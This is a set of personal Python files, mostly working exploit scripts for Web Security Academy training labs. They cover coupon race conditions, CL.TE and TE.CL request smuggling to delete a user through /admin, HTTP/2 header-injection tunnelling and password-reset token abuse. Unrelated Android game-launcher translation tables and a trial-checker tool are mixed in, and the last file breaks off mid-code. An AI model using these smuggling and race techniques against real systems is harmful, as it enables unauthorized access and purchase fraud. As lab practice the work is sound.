    print(f"[*]     burst of {n} fired+completed in {(t1 - t0) * 1000:.1f}ms")


def main():
    session = make_session()
    print("[*] Logging in and adding jacket to cart...")
    login(session)
    add_to_cart(session)

    for attempt in range(1, MAX_ATTEMPTS + 1):
        _, total = get_cart_total(session)
        print(f"[*] Attempt {attempt}: cart total before burst: ${total:.2f}")

        if total <= CREDIT:
            print(f"[+] Total ${total:.2f} already within credit! Checking out...")
            status, body = checkout(session)
            print(f"[*] Checkout status: {status}")
            if "congratulations" in body.lower() or "solved" in body.lower():
                print("[+] LAB SOLVED")
            return

        print(f"[*]     warming connection pool...")
        warm_pool(session, POOL_SIZE)

        csrf, _ = get_csrf(session, "/cart")
        fire_burst(session, csrf, POOL_SIZE)

        print(f"[*]     cooling down {COOLDOWN_SECONDS}s before checking result...")
        time.sleep(COOLDOWN_SECONDS)

        _, new_total = get_cart_total(session)
        if new_total is None:
            print("[!] Could not read cart total after burst, skipping")
            continue

        ratio = new_total / total if new_total < total else 1
        stacks = round(math.log(ratio, 0.8)) if ratio < 1 else 0
        print(f"[*] Attempt {attempt}: ${total:.2f} -> ${new_total:.2f}  (~{stacks} stack(s))")

        if new_total <= CREDIT:
            print(f"[+] Total ${new_total:.2f} within credit ${CREDIT:.2f}! Checking out...")
            status, body = checkout(session)
            print(f"[*] Checkout status: {status}")
            if "congratulations" in body.lower() or "solved" in body.lower():
                print("[+] LAB SOLVED")
            else:
                print("[*] Checkout response snippet:", body[:400])
            return

        print(f"[*] Not enough yet. Removing coupon and retrying after cooldown...")
        remove_coupon(session)
        time.sleep(COOLDOWN_SECONDS)

    print(f"[!] Gave up after {MAX_ATTEMPTS} attempts.")


if __name__ == "__main__":
    main()
```

===== recon_lab5_b.py =====
```
import requests, re, time

HOST = "0a71007b0376858480b2f8b7009a00cb.web-security-academy.net"
BASE = f"https://{HOST}"
EXPLOIT_ID = "0aa800a30370853880caf70501aa0096"
EMAIL_API = f"https://exploit-{EXPLOIT_ID}.exploit-server.net"

s = requests.Session()

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

r = s.get(f"{BASE}/forgot-password", timeout=15)
print("cookies after GET:", s.cookies.get_dict())
csrf = get_csrf(r.text)
print("csrf:", csrf)

r = s.post(f"{BASE}/forgot-password", data={"csrf": csrf, "username": "wiener"}, timeout=15)
print("POST status:", r.status_code)

time.sleep(2)
r = requests.get(f"{EMAIL_API}/email", timeout=15)
print(r.text[-3000:])
```

===== recon_lab5.py =====
```
import requests, re

HOST = "0a71007b0376858480b2f8b7009a00cb.web-security-academy.net"
BASE = f"https://{HOST}"

s = requests.Session()
r = s.get(f"{BASE}/forgot-password", timeout=15)
print("=== GET /forgot-password ===")
print("status:", r.status_code)
print(r.text)
print("cookies:", s.cookies.get_dict())
```

===== recon_lab6b.py =====
```
import requests

HOST = "0ae30038047f82ef8089ee34003000db.web-security-academy.net"
BASE = f"https://{HOST}"

r = requests.get(f"{BASE}/resources/static/users.js", timeout=15)
print(r.text)
```

===== recon_lab6.py =====
```
import requests, re

HOST = "0ae30038047f82ef8089ee34003000db.web-security-academy.net"
BASE = f"https://{HOST}"

s = requests.Session()

r = s.get(f"{BASE}/register", timeout=15)
print("=== GET /register ===")
print("status:", r.status_code)
print(r.text)
print("cookies:", s.cookies.get_dict())
```

===== smuggle_lab_clte.py =====
```
import socket, ssl, sys, time

HOST = "0ab4007203be925281ad846a007c0019.web-security-academy.net"
PORT = 443

def build_request(smuggled_path):
    inner = (
        f"GET {smuggled_path} HTTP/1.1\r\n"
        f"Host: localhost\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 10\r\n"
        f"\r\n"
        f"x="
    ).encode()
    body = b"0\r\n\r\n" + inner
    content_length = len(body)
    headers = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {content_length}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
    ).encode()
    return headers + body

def fire(smuggled_path):
    req = build_request(smuggled_path)
    ctx = ssl.create_default_context()
    sock = socket.create_connection((HOST, PORT), timeout=10)
    ssock = ctx.wrap_socket(sock, server_hostname=HOST)
    ssock.sendall(req + req)
    ssock.settimeout(5)
    data = b""
    try:
        while True:
            chunk = ssock.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    ssock.close()
    return data.decode(errors="replace")

def split_responses(data):
    parts = data.split("HTTP/1.1 ")
    return ["HTTP/1.1 " + p for p in parts if p.strip()]

if __name__ == "__main__":
    print("=== STEP 1: fire smuggled delete ===")
    resp = fire("/admin/delete?username=carlos")
    for i, r in enumerate(split_responses(resp)):
        print(f"--- resp {i+1} ---")
        print(r[:1200])

    time.sleep(2)

    print("\n=== STEP 2: smuggle a plain /admin to check current state ===")
    resp2 = fire("/admin")
    for i, r in enumerate(split_responses(resp2)):
        print(f"--- resp {i+1} ---")
        print(r[:2500])
```

===== smuggle_lab_telcl.py =====
```
import socket, ssl, sys, time

HOST = "0aaa0037042fb8a681ec58c8001a0035.web-security-academy.net"
PORT = 443

def build_request(smuggled_path):
    chunk_data = (
        f"GET {smuggled_path} HTTP/1.1\r\n"
        f"Host: localhost\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 15\r\n"
        f"\r\n"
        f"x=1"
    ).encode()
    chunk_size_hex = format(len(chunk_data), "x")
    body = f"{chunk_size_hex}\r\n".encode() + chunk_data + b"\r\n0\r\n\r\n"
    cl_line_len = len(f"{chunk_size_hex}\r\n")
    headers = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-length: {cl_line_len}\r\n"
        f"Connection: keep-alive\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
    ).encode()
    return headers + body

def fire(smuggled_path):
    req = build_request(smuggled_path)
    ctx = ssl.create_default_context()
    sock = socket.create_connection((HOST, PORT), timeout=10)
    ssock = ctx.wrap_socket(sock, server_hostname=HOST)
    ssock.sendall(req + req)
    data = b""
    deadline = time.time() + 6
    ssock.settimeout(1)
    while time.time() < deadline:
        try:
            chunk = ssock.recv(4096)
            if not chunk:
                break
            data += chunk
        except socket.timeout:
            continue
    ssock.close()
    return data.decode(errors="replace")

if __name__ == "__main__":
    path = sys.argv[1] if len(sys.argv) > 1 else "/admin"
    max_tries = 30
    for attempt in range(1, max_tries + 1):
        resp = fire(path)
        landed = "academyLabHeader" in resp and "blog-list" not in resp
        solved = "is-solved" in resp
        print(f"attempt {attempt}: landed_on_admin_template={landed} solved={solved}")
        if solved:
            print("\n*** SOLVED - stopping ***")
            print(resp[:4000])
            break
        if landed:
            print(resp[:3000])
            print("--- landed on admin template but not solved yet, check content above ---")
```

===== t0.py =====
```
T0 = [
"Starting access to the game files…",
"Shizuku unavailable: ",
"Shizuku isn't running. Open Shizuku, start it, then come back to the launcher.",
"Shizuku version is too old.",
"Allow the launcher access in the Shizuku window (it just appeared).",
"Access denied. Enable it for the launcher in the Shizuku app.",
"No access to the game files.",
"no access to the game files",
"no response",
": file is empty (0 bytes)\\n",
": read ",
" of ",
" bytes\\n",
"flagship","high-end","mid-range","low-end",
"GPU not detected",
" cores",
" GB RAM",
"\\nTier: ",
"Low","Medium","High","Off","Low","Medium","High","Minimum","Low","Medium","High",
"Shadow quality","Shadow map resolution and range",
"Lighting","Dynamic lighting quality",
"Ambient occlusion (SSAO)","Soft shadows in creases and corners",
"Screen-space reflections (SSLR)","Reflections on puddles, glass and cars",
"Volumetric fog","Light shafts and haze",
"Anti-aliasing","TAA is cleaner but slightly soft; FXAA is sharper; off gives jagged edges",
"Texture filtering","Texture sharpness on roads and walls at an angle",
"Distant detail (LOD)","Higher value: models simplify later",
"Characters in scene","NPC count and detail",
"Vehicles in scene","Car count and detail",
"Objects and buildings","Draw distance of small objects",
"Trees","Tree distance and density",
"Grass and bushes","Vegetation density",
"Effects (VFX)","Smoke, fire, explosions, particles",
"On",
"Depth of field","Blur of far and near background (low/medium/high values untested)",
"Film grain","Noise over the image",
"Motion blur","Smearing when the camera turns fast",
"View distance","Distance multiplier at which objects disappear",
"Reflections: fade start","Squared distance where reflections start to weaken",
"Reflections: fade end","Squared distance where reflections vanish completely",
"Min. resolution scale","DRS won't go below this (needs dynamic resolution on)",
"Max. resolution scale","DRS won't go above this",
"DRS FPS target","Frame rate DRS fits the resolution to",
"Scale steps","Number of steps between minimum and maximum",
"Downscale delay (frames)","Lower: DRS reacts to drops faster",
"Upscale delay (frames)","Higher: resolution recovers slower and jumps less",
"DRS by GPU time","Follow GPU frame time instead of CPU",
"DRS with frame manager","Match the scale to the FPS limit",
"Frame rate manager","The game switches FPS between responsive and idle mode on its own",
"FPS while playing","Manager limit during action",
"FPS when idle","Limit in menus and when nothing is happening",
"Active mode time, ms","How long high FPS lasts after input",
"Multithreaded rendering","Can raise FPS; causes crashes on some GPUs",
"Frame queue","0: lowest latency, more: smoother but with input delay",
"Separate submit thread (Vulkan)","Offloads the main thread",
"Secondary command buffers (Vulkan)","Experimental, off by default",
"Render straight to backbuffer","Saves a copy pass",
"Shader deduplication","Fewer shaders in the cache",
"Shader warm-up","Warms the cache, fewer stutters at the start",
"Single-thread warm-up","Off warms up faster but loads all cores",
"Game file-backed memory","Part of the game's memory comes from a file on disk. If the game crashes in the menu with “menu buffer mapping”, turn this off",
"Gyro aiming","Aim by tilting the phone",
"Motion aim (MotionAim)","Fine tuning below",
"MotionAim: X sensitivity","MotionAim: Y sensitivity",
"MotionAim: smoothing (frames)","Higher: smoother but laggier",
"Tilt steering","Steer the car by tilting the phone",
"Auto-aim only while aiming","Auto-aim only while moving",
"Gamepad steering follows heading","Car turning assist on gamepad",
"Aircraft control assist","Crouch toggle","Simplified QTEs",
"Fixed minimap","The map doesn't rotate with the camera",
"Floating move stick","The stick appears where you touch",
"Draw under the screen cutout","Auto-rotate","Pause on button","Pause when minimized",
"Send crash reports","Send usage data","Battery optimization warning",
"Splash screens at launch","Off: skip the logos (key not verified)",
"Kill-shot camera","Slow-motion camera on finishers (key not verified)",
"Crash camera","Third-person crash view (key not verified)",
"Could not open: ","Shizuku is not installed.",
"The launcher needs access to the game folder: via Shizuku or root. Follow the steps from top to bottom.",
"Root access granted","Have root? Grant it to the launcher","Checking root…",
]
assert len(T0)==155, len(T0)
```

===== t1.py =====
```
T1 = [
"In Magisk/KernelSU/APatch, allow root for “SR3 Launcher” and tap “Check”. Then Shizuku isn't needed",
"Check","Or Shizuku installed","Download the Shizuku app (Google Play or GitHub)","Download",
"Developer mode enabled","Settings → About phone → “Build number”, tap 7 times","About phone",
"Debugging enabled (wireless or USB)","Developer options → “Wireless debugging” (needs Wi‑Fi) or “USB debugging”","Developer options",
"Shizuku running","In Shizuku: “Start via wireless debugging” → “Pairing” → “Start”. After the phone reboots, start it again","Open Shizuku",
"Launcher access granted","Tap “Allow” in the Shizuku window. If there is no window, enable the launcher in Shizuku's app list",
"Start Shizuku first","Request","Game installed","Install ",
"Game settings file created","Launch the game once to the main menu and close it","Launch the game","Current: ",
"Render resolution","Native","Native (screen)   ",
"The lower the resolution, the higher the FPS and the cooler the phone. Native equals 1280p if the screen is 1280 pixels tall.",
"Dynamic resolution","The game lowers it to 60–80% when FPS drops",
"Frame rate and counter","Frame limit","Above 60 may heat the phone",
"In-game FPS counter","Off","Compact","Full","Built-in engine stats: FPS, frame time, load.",
"Game upscaler","Method","How the game stretches the image to the screen at lowered resolution","0 (default)",
"The engine has bilinear, CAS and EASU/RCAS (like FSR 1). Which number is which method can't be determined reliably: compare the image at 540p by eye.",
"Upscaler sharpness: 50%","Upscaler sharpness: ","CAS via pixel shader","Alternative sharpening mode, may be faster or slower",
"Launcher: resolution, graphics, FPS counter and hidden game parameters","Author: Tsifrokayf","Couldn't open the link",
"First-time setup","Match to your hardware","Auto · 60 FPS","Auto · 30 FPS",
"Starting values by GPU class. This isn't a measurement: after picking, check in the game with the FPS counter and adjust by hand.",
"Graphics presets (don't change the FPS limit):","Graphics","Sharpness and textures","Sharpness (CAS): 5%","Sharpness (CAS): ",
"Cube reflections","Environment reflections on metal and glass",
"High-resolution character textures","Sharper faces and clothes, more video memory",
"Post-processing","View distance and reflections","Dynamic resolution: fine tuning","Frame manager","Engine and threads (crash risk)","Controls","System",
"Restore originals","Save","▶  PLAY","Settings saved","Updates","Installed version ",". New versions come from GitHub Releases.",
"Check for updates","GitHub releases page","Checking…","Couldn't check: ","Version available: "," (you have ",
"\\nThe release has no APK, open the releases page.","Download and install ","Launcher update available: ","You have the latest version (",
"). On GitHub: ","Downloading ","Downloading… ","Couldn't download: ",
"Allow this app to install updates in the window that opened, then tap the button again.",
"File downloaded, confirm the installation in the system window.","Couldn't open the installer: ",
"Don't change","2 GB","3 GB","4 GB","6 GB","8 GB",
"Performance (needs root)","Needs root: grant it to the launcher in the “First-time setup” card.",
"All cores (don't change)","Cores for the game","Pins game threads to cores. Applied on launch",
"Game priority","The scheduler favors the game's threads. Applied on launch",
"Swap size (zram)","Compressed swap in RAM. Lasts until reboot",
"Swappiness","Higher: the system swaps memory out more readily","Apply swap","Restore swap",
"Cores and priority: apply to the running game",
"Core and priority settings are remembered and applied on every game launch from the launcher. Swap changes immediately and returns to what it was after the phone reboots.",
"Last launch: ","Couldn't read system data via root.","Needs root","Core data hasn't been read yet",
"Pick cores or a priority other than the defaults","Applying to the running game…","Couldn't run via root",
"The game isn't running: launch it and tap again","System data hasn't been read yet","Pick a swap size or swappiness",
"Restoring swap…","Changing swap…","Not enough free memory to recreate swap (used "," MB). Close apps and try again. ",
"Swap: "," GB. ","This device has no zram0. ","Couldn't turn swap off. ","Couldn't change the size, the previous one was restored. ",
"No access",
"The launcher edits the game's settings file, and Android doesn't let regular apps write to another app's folder. You need one of two methods:\\n\\n",
"OPTION A: root\\nIf you have Magisk, KernelSU or APatch, grant root to the “SR3 Launcher” app and tap “Check root”.\\n\\n",
"OPTION B: Shizuku (no root)\\n","1. Install Shizuku (the “Download Shizuku” button).\\n",
"2. Settings → About phone → “Build number”, tap 7 times (developer mode).\\n",
"3. Developer options → turn on “Wireless debugging” (needs Wi‑Fi).\\n",
"4. In Shizuku: “Start via wireless debugging” → “Pairing”, enter the code from settings, then “Start”.\\n",
"5. Come back to the launcher and tap “Allow” in the Shizuku window.\\n\\n",
"Without root you have to start Shizuku again after every phone reboot.",
"No access to the game files","Download Shizuku","Check root","Later",
"Couldn't read the settings file.\\n",
"The settings file hasn't been created yet. Launch the game once, then open the launcher again.",
"No access to the game files (root or Shizuku needed). Follow the steps in the “First-time setup” card.",
"Current   ","Original settings saved, you can restore them.","Settings loaded.",
]
assert len(T1)==155, len(T1)
```

===== t2.py =====
```
T2 = [
"Game settings file not found. Launch the game once.","Couldn't write the settings file.","Write error: ",
"There is no original copy yet: it's created on the first save.","Original settings restored.","Couldn't restore the original settings.","Error: ",
"Ultra","0|Off","1|On","Shadows: mode","Values 0–2 are taken from the settings file","1|1 (default)",
"Shadows: resolution","Higher: sharper shadows, heavier","0|0 (low)","3|3 (max)","Higher: models simplify later","0|0 (min)","2|2 (default)",
"Texture quality","Auto: the game chooses by video memory","-1|Auto (default)","Higher: sharper textures at an angle","6|6 (default)",
"Reflections","0|0 (default)","Hair (TressFX)","Lara's hair, heavy on the GPU","Tessellation","More geometry on ground and rocks",
"Screen effects","High-precision render targets","Fewer bands in gradients, heavier","Preset render scale",
"Extra resolution multiplier inside the game's presets",
"Part of the game's memory comes from a file on disk. If the game crashes with “buffer mapping”, turn this off",
"Fewer stutters at the start","Allow Shader Model 5","Compute shaders","TressFX allowed","High precision (float)","Create shaders ahead of time",
"Disable camera shake","Camera shake strength","0.600000|60% (default)","Crosshair always on screen","Aim with double tap","Aim by tilting the phone",
"Camera offset","Camera offset amount","25|25 (default)","Auto-aim","Aim assist mode","Vibration","Vibration strength","0.200000|20% (default)",
"Button hints","All collectibles","Internal game flag, effect not verified","All upgrades","Unlock all DLC","Bloom","Bokeh","Background blur from highlights",
"FXAA anti-aliasing","MSAA anti-aliasing","Heavy on the GPU","Shadows","4|4 (max)","Global illumination (LPV)","Mirrors and reflections",
"Texture resolution","Higher: more video memory","2|2 (high)","Render scale","Internal resolution scale, lower: faster",
"Vertical sync","On: FPS not above the screen refresh rate","Lazy shader creation","Merged render passes","Merged shadow maps","Reordered fog pass",
"Crowd instancing","Vegetation instancing","Skip small copy passes","Stencil clear in the draw call","Crowd density","Fewer people in the crowd: more FPS",
"1.000000|100% (default)","Particle limit","Smoke, sparks, dust","25000|25k","50000|50k","100000|100k (default)","200000|200k",
"Disable cloth physics","Gives an FPS boost on weak hardware","Disable wind on cloth","Disable shadows completely","Raises FPS sharply, the image looks flat",
"Skip splash screens at launch","Skip videos","Skip cutscenes","Drop the body when taking cover","Aim assist","Target lock display","Extra tilt control",
"Values come from the developers' table for your GPU class (Feral). Check in the game with the FPS counter.",
"Starting values by GPU class. This isn't a measurement: check in the game with the FPS counter and adjust by hand.",
"Tuned for ","60 FPS (smoothness first)","30 FPS (quality first)"," (tier: ",", target "," FPS). Tap “Save” or “Play”.",
"Graphics presets","Sets resolution and graphics parameters. Doesn't change the FPS limit.","Debug flags","World and cutscenes",
"Preset “","” selected. Tap “Save” or “Play”. Check FPS with the in-game counter."," FPS (tier: ","). Tap “Save” or “Play”.",
"Launching the game…","Couldn't launch the game: ","code ",
"Cores: ","Cores: "," GHz","\\nRAM: "," GB, available "," GB","\\nSwap: "," GB, used ","\\nSwap: none"," GB)",
"Without the weakest cores","Only the fastest cores","Without the fastest core (less heat)",
"Normal (don't change)","Raised (−5)","High (−10)","Low (+5)",
r'''echo \"threads: $n; cores (threads): $L priority: $(ps -o NI -p $pid|tail -n1|tr -d ' ')\";''',
"no releases yet","GitHub responded with code ","download failed, code ","downloaded file is too small",
]
assert len(T2)==149, len(T2)
```

===== te_cl_smuggle.py =====
```
#!/usr/bin/env python3
import socket, ssl, sys, re

HOST = sys.argv[1] if len(sys.argv) > 1 else "0a32003704f4d30182077e7400630039.web-security-academy.net"
PORT = 443

req = (
    "POST / HTTP/1.1\r\n"
    "Host: {host}\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-length: 4\r\n"
    "Transfer-Encoding: chunked\r\n"
    "\r\n"
    "5e\r\n"
    "POST /404 HTTP/1.1\r\n"
    "Content-Type: application/x-www-form-urlencoded\r\n"
    "Content-Length: 15\r\n"
    "\r\n"
    "x=1\r\n"
    "0\r\n"
    "\r\n"
).format(host=HOST).encode()

ctx = ssl.create_default_context()
raw_sock = socket.create_connection((HOST, PORT), timeout=10)
sock = ctx.wrap_socket(raw_sock, server_hostname=HOST)

# Send BOTH copies in one single write - no gap between them at all.
sock.sendall(req + req)

sock.settimeout(10)
data = b""
try:
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass
sock.close()

print(f"[total bytes read: {len(data)}]\n")

parts = re.split(rb"(?=HTTP/1\.1 \d{3})", data)
parts = [p for p in parts if p.strip()]

print(f"[found {len(parts)} response(s) in the stream]\n")
for i, p in enumerate(parts, 1):
    status = p.split(b"\r\n", 1)[0].decode(errors="replace")
    print(f"--- response {i}: {status} ---")

if len(parts) >= 2:
    status2 = parts[1].split(b"\r\n", 1)[0].decode(errors="replace")
    if "404" in status2:
        print("\n[+] Desync confirmed - 2nd response is 404. Refresh the lab page to check the Solved banner.")
    else:
        print(f"\n[-] Got 2 responses but 2nd wasn't 404 ({status2}). Paste me this output.")
else:
    print("\n[-] Still only one response. Paste me this output.")
```

===== test_confirm2.py =====
```
import requests

HOST = "0ae30038047f82ef8089ee34003000db.web-security-academy.net"
BASE = f"https://{HOST}"

s = requests.Session()
s.get(f"{BASE}/register", timeout=15)

r = s.post(f"{BASE}/confirm?token[]=", timeout=15)
print("sent URL:", r.request.url)
print("status:", r.status_code)
print("body:", r.text[-300:])

# try with raw socket to avoid any requests-library re-encoding
import socket, ssl
ctx = ssl.create_default_context()
sock = socket.create_connection((HOST, 443), timeout=15)
tls = ctx.wrap_socket(sock, server_hostname=HOST)
req = (
    "POST /confirm?token[]= HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    "Content-Length: 0\r\n"
    "Connection: close\r\n"
    "\r\n"
)
tls.sendall(req.encode())
resp = b""
while True:
    chunk = tls.recv(4096)
    if not chunk:
        break
    resp += chunk
print("\n=== raw HTTP/1.1 request result ===")
print(resp.decode(errors="replace"))
```

===== test_confirm.py =====
```
import requests, re

HOST = "0ae30038047f82ef8089ee34003000db.web-security-academy.net"
BASE = f"https://{HOST}"

s = requests.Session()
r = s.get(f"{BASE}/register", timeout=15)
cookies = s.cookies.get_dict()
print("cookies:", cookies)

# test arbitrary token
r = s.post(f"{BASE}/confirm?token=1", timeout=15)
print("token=1 ->", r.status_code, r.text[-300:])

# test missing token
r = s.post(f"{BASE}/confirm", timeout=15)
print("no token ->", r.status_code, r.text[-300:])

# test empty token
r = s.post(f"{BASE}/confirm?token=", timeout=15)
print("token= (empty) ->", r.status_code, r.text[-300:])

# test token[]=
r = s.post(f"{BASE}/confirm?token[]=", timeout=15)
print("token[]= ->", r.status_code, r.text[-300:])
```

===== test_single_coupon.py =====
```
#!/usr/bin/env python3
import re, sys
import requests
from urllib.parse import urlparse

LAB = "https://0a72000803b605ef80aba3ee002b0069.web-security-academy.net"
USER = "wiener"
PASS = "peter"
JACKET_ID = 1

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0"})

r = s.get(f"{LAB}/login", timeout=10)
csrf = get_csrf(r.text)
r = s.post(f"{LAB}/login", data={"csrf": csrf, "username": USER, "password": PASS}, timeout=10)
print("Login redirect URL:", r.url)

r = s.get(f"{LAB}/product?productId={JACKET_ID}", timeout=10)
csrf = get_csrf(r.text)
r = s.post(f"{LAB}/cart", data={"csrf": csrf, "productId": str(JACKET_ID), "redir": "PRODUCT", "quantity": "1"}, timeout=10)
print("Add-to-cart status:", r.status_code)

r = s.get(f"{LAB}/cart", timeout=10)
print("Cart page status:", r.status_code)
csrf = get_csrf(r.text)
print("Cart csrf:", csrf)
print("--- cart page total/coupon snippet ---")
for line in r.text.splitlines():
    if "Total" in line or "coupon" in line.lower() or "cart-row" in line.lower():
        print(line.strip())

print("\n--- Sending ONE plain coupon POST, full response ---")
r = s.post(f"{LAB}/cart/coupon", data={"csrf": csrf, "coupon": "PROMO20"}, timeout=10, allow_redirects=False)
print("Status:", r.status_code)
print("Headers:", dict(r.headers))
print("Body:", r.text[:500])

r2 = s.get(f"{LAB}/cart", timeout=10)
print("\n--- cart after one coupon apply ---")
for line in r2.text.splitlines():
    if "Total" in line or "coupon" in line.lower():
        print(line.strip())
```

===== translate.py =====
```
import re, glob, os, sys
D = os.path.expanduser('~/sr3-launcher/app/src/main/java/com/sr3launcher')
os.chdir(D)
CY = re.compile('[А-Яа-яЁё]')
LIT = re.compile(r'"((?:[^"\\\n]|\\.)*)"')
def is_comment(l):
    s = l.lstrip()
    return s.startswith('//') or s.startswith('*') or s.startswith('/**')
files = sorted(glob.glob('*.java'))
uniq = []
for f in files:
    for l in open(f, encoding='utf-8'):
        if is_comment(l): continue
        for m in LIT.finditer(l):
            if CY.search(m.group(1)) and m.group(1) not in uniq: uniq.append(m.group(1))
exec(open(os.path.expanduser('~/t0.py'), encoding='utf-8').read())
exec(open(os.path.expanduser('~/t1.py'), encoding='utf-8').read())
exec(open(os.path.expanduser('~/t2.py'), encoding='utf-8').read())
T = T0 + T1 + T2
assert len(uniq) == len(T) == 459, (len(uniq), len(T))
assert uniq[6].startswith('Нет доступа к файлам игры') and uniq[290] == 'Нет доступа' and uniq[458].startswith('скачанный файл'), 'source differs from expected'
mp = dict(zip(uniq, T))
left = 0
for f in files:
    out = []
    for l in open(f, encoding='utf-8'):
        if not is_comment(l):
            l = LIT.sub(lambda m: '"' + mp.get(m.group(1), m.group(1)) + '"', l)
        out.append(l)
    open(f, 'w', encoding='utf-8').write(''.join(out))
G = os.path.expanduser('~/sr3-launcher/app/build.gradle')
g = open(G, encoding='utf-8').read().replace('Лаунчер', 'Launcher')
open(G, 'w', encoding='utf-8').write(g)
print('translated', len(mp), 'strings')
for f in files:
    for i, l in enumerate(open(f, encoding='utf-8'), 1):
        if not is_comment(l) and CY.search(re.sub(r'//.*$', '', l)): left += 1; print('LEFT', f, i, l.strip()[:100])
print('remaining Cyrillic code lines:', left)
```

===== trial_checker.py =====
```
#!/usr/bin/env python3
"""
Free Trial Trust Checker v1
Run: python trial_checker.py
"""

import os
import sys
import time
from ddgs import DDGS
from groq import Groq

GROQ_API_KEY = "REDACTED"
MAX_SNIPPET_CHARS = 300
DELAY_BETWEEN_QUERIES = 2

def search_ddg(query, max_results=5):
    try:
        ddgs = DDGS()
        results = list(ddgs.text(query, max_results=max_results))
        return results
    except Exception as e:
        print(f"  [search failed for '{query}': {e}]")
        return []

def main():
    company = input("Enter company/service name: ").strip()
    if not company:
        print("No company entered. Exiting.")
        sys.exit(1)

    queries = [
        f"{company} free trial cancel",
        f"{company} trustpilot reviews",
        f"{company} reddit scam trial",
        f"{company} cancellation difficult",
    ]

    all_snippets = []
    print(f"\nSearching for signals on: {company}\n")

    for i, q in enumerate(queries):
        print(f"[{i+1}/{len(queries)}] {q}")
        results = search_ddg(q)
        if not results:
            print("  no results")
        for r in results:
            title = (r.get("title") or "").strip()
            body = (r.get("body") or "").strip()[:MAX_SNIPPET_CHARS]
            if title or body:
                all_snippets.append(f"- {title}: {body}")
        if i < len(queries) - 1:
            time.sleep(DELAY_BETWEEN_QUERIES)

    if not all_snippets:
        print("\nNo search results found across any query. Cannot assess.")
        sys.exit(1)

    seen = set()
    unique_snippets = []
    for s in all_snippets:
        if s not in seen:
            seen.add(s)
            unique_snippets.append(s)

    combined_text = "\n".join(unique_snippets)
    print(f"\nCollected {len(unique_snippets)} unique snippets. Sending to Groq...\n")

    client = Groq(api_key=GROQ_API_KEY)
    system_prompt = (
        "You are a consumer protection analyst. Given search snippets about a company's "
        "free trial and cancellation practices, output: 1) A risk level (LOW, MEDIUM, or HIGH) "
        "for trial/cancellation traps, 2) A 3-4 line summary of specific red flags or reassurances "
        "found, citing patterns not single complaints. "
        "Do not state specific dollar figures, dates, settlement amounts, or statistics unless "
        "they appear verbatim in the snippets provided. If snippets mention a fine, lawsuit, or "
        "regulatory action but do not give exact figures, describe it in general terms only "
        "(e.g. 'has faced regulatory action' rather than inventing a number). "
        "If snippets are insufficient or contradictory, "
        "say so honestly instead of guessing."
    )
    user_content = f"Company: {company}\n\nSearch snippets:\n{combined_text}"

    try:
        response = client.chat.completions.create(
            model="llama-3.3-70b-versatile",
            messages=[
                {"role": "system", "content": system_prompt},
                {"role": "user", "content": user_content},
            ],
            temperature=0.3,
            max_tokens=300,
        )
        result = response.choices[0].message.content.strip()
    except Exception as e:
        print(f"Error calling Groq API: {e}")
        sys.exit(1)

    print("=" * 50)
    print("FREE TRIAL TRUST CHECKER REPORT")
    print("=" * 50)
    print(f"Company: {company}")
    print("-" * 50)
    print(result)
    print("=" * 50)

if __name__ == "__main__":
    main()
```

===== try_reset.py =====
```
import requests, re

HOST = "0a71007b0376858480b2f8b7009a00cb.web-security-academy.net"
BASE = f"https://{HOST}"

TOKEN = "27d2766a054c26774178a5ae96d7c6a0471f9dc6"

r = requests.get(f"{BASE}/forgot-password?user=carlos&token={TOKEN}", timeout=15)
print("status:", r.status_code)
print(r.text[-3000:])
```

===== tunnel1.py =====
```
import h2.connection, h2.config, socket, ssl, time

LAB_HOST = "0a77008d03a2aae48204249f001d005a.web-security-academy.net"

ctx = ssl.create_default_context()
ctx.set_alpn_protocols(["h2"])
sock = socket.create_connection((LAB_HOST, 443), timeout=10)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

config = h2.config.H2Configuration(client_side=True, validate_outbound_headers=False, normalize_outbound_headers=False)
conn = h2.connection.H2Connection(config=config)
conn.initiate_connection()
s.sendall(conn.data_to_send())

body = b"search=x" + b"A" * 700  # padding so real body exceeds smuggled Content-Length

injected_name = "foo: bar\r\nContent-Length: 500\r\n\r\nsearch=x"

headers = [
    (":method", "POST"),
    (":authority", LAB_HOST),
    (":scheme", "https"),
    (":path", "/"),
    ("content-type", "application/x-www-form-urlencoded"),
    ("content-length", str(len(body))),
    (injected_name, "xyz"),
]

sid = conn.get_next_available_stream_id()
conn.send_headers(sid, headers, end_stream=False)
conn.send_data(sid, body, end_stream=True)
s.sendall(conn.data_to_send())

s.settimeout(8)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            break
        data += chunk
        events = conn.receive_data(chunk)
        for e in events:
            if isinstance(e, h2.events.DataReceived):
                pass
        s.sendall(conn.data_to_send())
except (socket.timeout, Exception) as ex:
    pass

print(data.decode(errors="replace"))
```

===== tunnel2.py =====
```
import h2.connection, h2.config, socket, ssl

LAB_HOST = "0a77008d03a2aae48204249f001d005a.web-security-academy.net"

def run(path_for_shortresponse):
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

    config = h2.config.H2Configuration(client_side=True, validate_outbound_headers=False, normalize_outbound_headers=False)
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    s.sendall(conn.data_to_send())

    injected_name = (
        "foo: bar\r\n"
        "\r\n"
        "GET /admin HTTP/1.1\r\n"
